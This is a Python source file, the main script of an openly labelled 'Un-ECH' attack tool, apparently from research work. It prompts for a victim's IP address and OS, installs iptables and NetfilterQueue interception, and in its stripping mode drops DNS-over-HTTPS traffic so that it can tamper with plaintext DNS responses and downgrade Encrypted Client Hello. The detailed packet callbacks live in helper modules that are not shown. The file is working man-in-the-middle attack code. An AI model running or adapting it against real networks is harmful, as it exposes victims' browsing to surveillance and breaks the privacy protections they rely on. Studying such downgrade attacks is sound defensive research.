# Main Attacker Code:

# General Libraries:
import sys
import signal
import threading
from netfilterqueue import NetfilterQueue

#Specific Helper Functions:
from helper_functs.iptableRulesGen import iptableRulesSet,iptableRulesDrop,dnsQueueNum,dohQueueNum
from helper_functs.noDoHattack import noDoHAttackParam
from helper_functs.NFQUEUECallbackFuncs import noDoHAttackCallback,echDowngradeCallback
from helper_functs.ipFormCheck import ipFormCheck

print("\nUn-Encrypted Client Hello (Un-ECH) Attack")
print("\n")
print("ATTACK MODES*:")
print("---------------")
print("1. Do-Nothing (D-N) Mode")
print("2. ECH Stripping In-Middle (ECHstripIM) Mode")
print("    a. Full")
print("    b. Partial")
print("*Refer to README file for more details about each mode.\n")

mode=input("-> Please select which attack mode would you like to perform [1]: ").strip()

if (mode!=""and mode!="1"and mode!="2"):
    print(f"! Error: '{mode}' is not a valid mode. Please choose 1 or 2 and try again!")
    sys.exit(1)

if (mode==""):
    mode="1"

if (mode=="1"):
    scale=0
    attackProb=1

if (mode=="2"):
    scale=input("-> Please select which scale (full or partial) the attack should perform using this mode [a]: ").strip()

    if (scale!=""and scale!="a"and scale!="b"):
        print(f"! Error: '{scale}' is not a valid scale. Please choose a or b and try again!")
        sys.exit(1)

    if (scale==""):
        scale="a"

    attackProb=input("-> Please enter the probability (0-1) that the attack fires on any given packet [1]: ").strip()

    if (attackProb==""):
        attackProb="1"

    try:
        attackProb=float(attackProb)
    except ValueError:
        print(f"! Error: '{attackProb}' is not a valid probability. Please enter a number between 0 and 1 and try again!")
        sys.exit(1)

    if ((attackProb<0)or(attackProb>1)):
        print(f"! Error: '{attackProb}' is out of range. Please enter a number between 0 and 1 and try again!")
        sys.exit(1)

victimIP=input("-> Please enter the Victim's IP address: ").strip()
victimType=input("-> Please enter the Victim's type (OS): ").strip()

if ((victimIP=="") or (victimType=="")):
    print("! Error: Both Victim's IP address and Type are required. Please try again!")
    sys.exit(1)

isvictimIPValid=ipFormCheck(victimIP)

if (isvictimIPValid==False):
    print("! Error: Victim's IP address has the wrong form. Please re-enter it and try again!") 
    sys.exit(1)

print("\n")
print("\nOVERVIEW:")
print("----------")

DoHResolverIPs=noDoHAttackParam() #load DoH resolver IP list
iptableRulesNum=iptableRulesSet(DoHResolverIPs,mode,victimIP) #we add the iptable rules to redirect plaintext DNS/DoH responses into our NFQUEUE

dohQueue=None
dnsQueue=None

try:
    if (mode=="2"):
        dohQueue=NetfilterQueue() #then we create the queue object the DoH specific iptables rule above feeds to, so that we can drop these DoH packets (using callback)
        dohQueue.bind(dohQueueNum,noDoHAttackCallback(victimIP, victimType, attackProb)) #then we hand the queue our callback
        dohThread=threading.Thread(target=dohQueue.run,daemon=True) #to avoid .run() blocking the dns .run(), we use threading. 
        #note:.run() blocks here forever; unless of course interrupted by an interrput (such as KeyboardInterrupt)
        dohThread.start()

        dnsQueue=NetfilterQueue() #same for plaintext DNS;
        dnsQueue.bind(dnsQueueNum,echDowngradeCallback(mode,scale,victimIP, victimType,attackProb))

    if (mode=="2"):
        print("\n>>> The ECHstripIM Mode is now running! Please press Ctrl+C to exit!")
        dnsQueue.run() 
    else:
        print(">>> The D-N Mode is now running! Please press Ctrl+C to exit!")
        signal.pause()
except KeyboardInterrupt:
    print("\n>>> Attack stopped and removing IPtables rules...")
except Exception as error:
    print(f"! Error: Queue setup failed ({error}). Removing IPtables rules...")
finally:
    if dnsQueue is not None:#after such an interrupt, we unbind the queues to clean up and remove the iptable rules
        dnsQueue.unbind()
    if dohQueue is not None:
        dohQueue.unbind()

    iptableRulesDrop(iptableRulesNum)
    sys.exit(0)